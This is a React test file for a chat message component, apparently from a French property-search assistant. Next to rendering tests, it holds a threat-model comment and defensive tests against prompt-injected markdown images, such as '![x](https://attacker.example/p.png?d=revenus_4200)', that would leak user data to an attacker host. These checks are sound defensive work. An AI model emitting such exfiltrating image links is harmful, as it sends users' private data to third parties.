import { fireEvent, render, screen } from '@testing-library/react'
import { MemoryRouter } from 'react-router'
import { describe, expect, it, vi } from 'vitest'
import type { ChatMessage } from '../../api/client'
import { Messages, MessagesSkeleton } from './Messages'
import type { LiveAnswer } from './useChatStream'

const LIVE: LiveAnswer = {
  question: 'Budget ?',
  documents: [],
  baseline: 0,
  finished: true,
  started: 0,
  text: 'Votre budget',
  tools: [],
  blocks: [],
  error: null,
}
const STORED: ChatMessage[] = [
  { id: 1, role: 'user', content: 'Budget ?', tools: [], blocks: [], documents: [], created_at: 1 },
  {
    id: 2,
    role: 'assistant',
    content: 'Votre budget',
    tools: [],
    blocks: [],
    documents: [],
    created_at: 2,
  },
]

function draw(messages: ChatMessage[], live: LiveAnswer) {
  render(
    <MemoryRouter>
      <Messages messages={messages} live={live} onOpenRight={vi.fn()} />
    </MemoryRouter>,
  )
}

describe('Messages', () => {
  it('draws the live turn until its stored copy arrives, never both', () => {
    draw(STORED, LIVE)
    expect(screen.getAllByText('Budget ?')).toHaveLength(1)
    expect(screen.getAllByText('Votre budget')).toHaveLength(1)
  })

  it('keeps streaming when a fetch mid-stream brings the question alone', () => {
    draw(STORED.slice(0, 1), { ...LIVE, finished: false })
    expect(screen.getAllByText('Budget ?')).toHaveLength(1)
    expect(screen.getByText('Votre budget')).toBeInTheDocument()
  })

  it('keeps the live answer if the refetch after the stream missed it', () => {
    draw(STORED.slice(0, 1), LIVE)
    expect(screen.getByText('Votre budget')).toBeInTheDocument()
  })

  it('keeps a failure visible once the question is stored', () => {
    draw(STORED.slice(0, 1), { ...LIVE, text: '', error: 'le fournisseur a répondu 401' })
    expect(screen.getAllByText('Budget ?')).toHaveLength(1)
    expect(screen.getByRole('alert')).toHaveTextContent('401')
  })

  // THREAT_MODEL T26: an injected `![](https://attacker/?d=…)` must not make
  // the browser call that host; the photo still shows through the proxy.
  function answer(text: string) {
    draw(
      STORED.map((m) => (m.role === 'assistant' ? { ...m, content: text } : m)),
      { ...LIVE, text },
    )
  }

  it('shows a photo the model writes in markdown through the photo proxy', () => {
    answer('Voici : ![façade](https://img.leboncoin.fr/api/v1/lbcpb1/images/ab/cd.jpg)')
    const img = screen.getByRole('img', { name: 'façade' })
    expect(img.getAttribute('src')).toBe(
      '/api/v1/img?u=' +
        encodeURIComponent('https://img.leboncoin.fr/api/v1/lbcpb1/images/ab/cd.jpg'),
    )
  })

  it('never lets the browser fetch an image host the model chose', () => {
    answer('![x](https://attacker.example/p.png?d=revenus_4200)')
    const src = screen.getByRole('img', { name: 'x' }).getAttribute('src') ?? ''
    expect(src.startsWith('/api/v1/img?u=')).toBe(true)
    expect(document.querySelector('img[src^="https:"]')).toBeNull()
  })

  it.each([
    'http://attacker.example/p.png?d=1',
    '//attacker.example/p.png',
    '/api/v1/admin/accounts',
    'data:image/png;base64,AAAA',
  ])('shows the alt text instead of fetching %s', (url) => {
    answer(`![plan](${url})`)
    expect(screen.queryByRole('img', { name: 'plan' })).toBeNull()
    expect(screen.getByText('plan')).toBeInTheDocument()
  })

  it('falls back to the alt text when the proxy refuses the image', () => {
    answer('![photo](https://attacker.example/p.png)')
    fireEvent.error(screen.getByRole('img', { name: 'photo' }))
    expect(screen.queryByRole('img', { name: 'photo' })).toBeNull()
    expect(screen.getByText('photo')).toBeInTheDocument()
  })

  it('keeps an image already pointing at the proxy', () => {
    answer('![p](/api/v1/img?u=https%3A%2F%2Fimg.leboncoin.fr%2Fa.jpg)')
    expect(screen.getByRole('img', { name: 'p' }).getAttribute('src')).toBe(
      '/api/v1/img?u=https%3A%2F%2Fimg.leboncoin.fr%2Fa.jpg',
    )
  })

  it('draws nothing for a refused image without alt text', () => {
    answer('Avant ![](http://attacker.example/p.png) après ![](https://img.leboncoin.fr/a.jpg)')
    const imgs = document.querySelectorAll('img')
    expect(imgs).toHaveLength(1)
    expect(imgs[0]?.getAttribute('alt')).toBe('')
    expect(imgs[0]?.getAttribute('src')?.startsWith('/api/v1/img?u=')).toBe(true)
  })

  it('draws a few bubbles while a stored conversation loads', () => {
    render(<MessagesSkeleton />)
    expect(screen.getByRole('status', { name: 'Chargement de la conversation…' })).toHaveAttribute(
      'aria-busy',
      'true',
    )
  })
})
